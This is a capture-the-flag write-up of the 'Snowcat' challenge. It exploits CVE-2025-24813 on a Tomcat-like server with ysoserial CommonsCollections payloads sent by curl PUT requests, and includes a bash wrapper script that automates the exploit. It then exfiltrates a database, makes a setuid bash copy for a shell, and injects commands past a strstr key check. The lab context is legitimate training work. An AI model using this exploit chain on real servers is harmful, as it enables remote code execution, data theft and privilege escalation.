<img src="../images/SnowCatBanner.png"
	alt="Snowcat Banner"
	style="display: block; margin: 0 auto"/>
	
<img src="../images/SnowCat.png"
	alt="Snowcat"
	style="display: block; margin: 0 auto"/>

Logging into the terminal, we're asked to check the server and see if it's vulnerable to [CVE-2025-24813](https://nvd.nist.gov/vuln/detail/CVE-2025-24813). The notes.md file gives us a good starting point.  

```
# Remote Code Execution exploiting RCE-2025-24813

Snowcat is a webserver adapted to life in the arctic.
Can you help me check to see if Snowcat is vulnerable to RCE-2025-24813 like its cousin Tomcat?

## Display ysoserial help, lists payloads, and their dependencies:

  java -jar ysoserial.jar


## Identify what libraries are used by the Neighborhood Weather Monitoring system

## Use ysoserial to generate a payload

Store payload in file named payload.bin

## Attempt to exploit RCE-2025-24813 to execute the payload

export HOST=TODO_INSERT_HOST
export PORT=TODO_INSERT_PORT
export SESSION_ID=TODO_INSERT_SESSION_ID

curl -X PUT \
  -H "Host: ${HOST}:${PORT}" \
  -H "Content-Length: $(wc -c < payload.bin)" \
  -H "Content-Range: bytes 0-$(($(wc -c < payload.bin)-1))/$(wc -c < payload.bin)" \
  --data-binary @payload.bin \
  "http://${HOST}:${PORT}/${SESSION_ID}/session"

curl -X GET \
  -H "Host: ${HOST}:${PORT}" \
  -H "Cookie: JSESSIONID=.${SESSION_ID}" \
  "http://${HOST}:${PORT}/"

# Privilege Escalation

The Snowcat server still uses some C binaries from an older system iteration.
Replacing these has been logged as technical debt.
<TOOD_INSERT_ELF_NAME> said he thought these components might create a privilege escalation vulnerability.
Can you prove these components are vulnerable by retrieving the key that is not used by the Snowcat hosted Neighborhood Weather Monitoring Station?
```

To run the exploit, we need the HOST and PORT.  We can use netstat to see what ports any services might be listening on:

<img src="../images/SnowCatListeningServices.png"
	alt="Listening Services"
	style="display: block; margin: 0 auto"/>

Next we need to find out what libraries the Weather Monitoring system uses.  

<img src="../images/SnowCatLibraries.png"
	alt="Weather Monitoring Libraries"
	style="display: block; margin: 0 auto"/>
	
We can tell it's using the commons.collections library, but we're not sure what version. ysoserial has a number of commons.collections payloads so I just started trying them:

<img src="../images/SnowCatysoserialPayloads.png"
	alt="ysoserial payloads"
	style="display: block; margin: 0 auto"/>

To make a payload we can run:

```
$ java -jar ysoserial.jar CommonsCollections1 id > payload.bin
```
  
Then to run the exploit:

```
$ python3 CVE-2025-24813.py --host localhost --port 80 --base64-payload $(cat payload.bin | base64 -w0)
```
<img src="../images/SnowCatExploitCommons1.png"
	alt="Commons 1"
	style="display: block; margin: 0 auto"/>
	
The 409 error is to be expected, but the 500 error means our payload didn't execute properly.

Using CommonsCollections7 gets us a 200 code, but we have no feedback on our command. 

<img src="../images/SnowCatExploitCommons7.png"
	alt="Commons 7"
	style="display: block; margin: 0 auto"/>
	
The payload 

```
touch /tmp/out  
```

showed the exploit was working:

<img src="../images/SnowCatTmpOut.png"
	alt="/tmp/out"
	style="display: block; margin: 0 auto"/>

But I couldn't get any output to redirect to the out file whether with a bent pipe it > /tmp/out or with a tee command: 'id | tee /tmp/out'

After a lot of head scratching, I came up with a script to get a new session cookie, create a payload that wrote and executed a script as snowcat, then ran the CVE exploit.  All I had to do was run my script with the command I wanted to execute as a parameter.

```
#!/bin/bash
CMD=$1
echo '#!/bin/bash' > /tmp/runaswebuser.sh
echo '' >> /tmp/runaswebuser.sh
echo $CMD '> /tmp/out' >> /tmp/runaswebuser.sh
echo 'chmod 777 /tmp/runaswebuser.sh' >> /tmp/runaswebuser.sh
echo 'chmod 666 /tmp/out' >> /tmp/runaswebuser.sh
chmod 777 /tmp/runaswebuser.sh
HOST='localhost'
PORT=80
curl -s -I -b cookies.txt -c cookies.txt -X GET http://$HOST:$PORT > /dev/null
SESSION_ID=$(cat cookies.txt | grep JSESSIONID | rev | cut -f 1 | rev)
# echo 'GOT SESSION' $SESSION_ID
rm cookies.txt
java -jar ysoserial.jar CommonsCollections7 '/tmp/runaswebuser.sh' > payload.bin
python3 CVE-2025-24813.py --host $HOST --port $PORT --base64-payload $(base64 -w0 payload.bin) --session-id $SESSION_ID >/dev/null
rm payload.bin
cat /tmp/out
rm /tmp/runaswebuser.sh
# rm /tmp/out
```

<img src="../images/SnowCatScript.png"
	alt="Script Execution"
	style="display: block; margin: 0 auto"/>

For commands that took time to run, I just had to wait until they finished then I could read read the contents of /tmp/out.

Now that I had command execution as snowcat, I explored the file system.  I found a database at 

```
/usr/local/snowcat/webapps/ROOT/WEB-INF/classes/weather.db
```

I exfilled it by converting it to base64 and copying it over to my machine:

```
$ ./runassnowcat.sh 'base64 /usr/local/snowcat/webapps/ROOT/WEB-INF/classes/weather.db'
```

<img src="../images/SnowCatDatabaseExfil.png"
	alt="Database Exfil"
	style="display: block; margin: 0 auto"/>

Then back on my machine I converted it back:

```
$ base64 -d weather.db64
```


<img src="../images/SnowCatDatabase.png"
	alt="Database"
	style="display: block; margin: 0 auto"/>

I couldn't find anywhere to use the admin password, though.  At this point, I realized I could simply get a shell as snowcat by addding the sticky bit to a copy of bash:

```
$ ./runassnowcat.sh 'cp /bin/bash /tmp/bash; chmod 4755 /tmp/bash'
$ /tmp/bash -p
```

<img src="../images/SnowCatSnowcatShell.png"
	alt="Shell as Snowcat"
	style="display: block; margin: 0 auto"/>
	
After some more searching, I found the weather commands in /usr/local/weather  To run them we need a key. There is one embedded in the user's home directory in the weather-jsps/dashboard.jsp file.  

<img src="../images/SnowCatWeatherKey.png"
	alt="Key"
	style="display: block; margin: 0 auto"/>

I exfilled the binaries the same way I did with the database and examined them using ghidra.  

<img src="../images/SnowCatGhidraMain.png"
	alt="Main Function"
	style="display: block; margin: 0 auto"/>

To validate the key, the program sends the parameter passed in with the execution to the is_key_authorized funciton.  This function uses [strstr](https://www.ibm.com/docs/en/i/7.4.0?topic=functions-strstr-locate-substring) to compare the key given in the command to a key it retrieves from the authorized_keys file.  However, strstr only checks that the key is in the string submitted by the user, so we should be able to concatenate commands onto it.

<img src="../images/SnowCatGhidraIsKeyAuthorized.png"
	alt="is_key_authorized"
	style="display: block; margin: 0 auto"/>

Since the weather commands have the sticky bit set, we should be able to run the commands as the weather user:

<img src="../images/SnowCatWeatherCommands.png"
	alt="Weather Commands"
	style="display: block; margin: 0 auto"/>
	

<img src="../images/SnowCatAuthorizedKeys.png"
	alt="Authorized Keys"
	style="display: block; margin: 0 auto"/>

In retrospect, it doesn't appear that the lateral movement to snowcat using the RCE was even necessary; we have access to the dashboard.jsp file with the key as user, and to the weather binaries binaries.  

<h4 style="text-align: left;"><a href="HackAGnome.md" style="text-decoration: none; color: red"</a><< Hack-a-Gnome</h4><h4 style="text-align: right;"><a href="SchrodingersScope.md" style="text-decoration: none; color: green"</a>Schrödinger's Scope >></h4>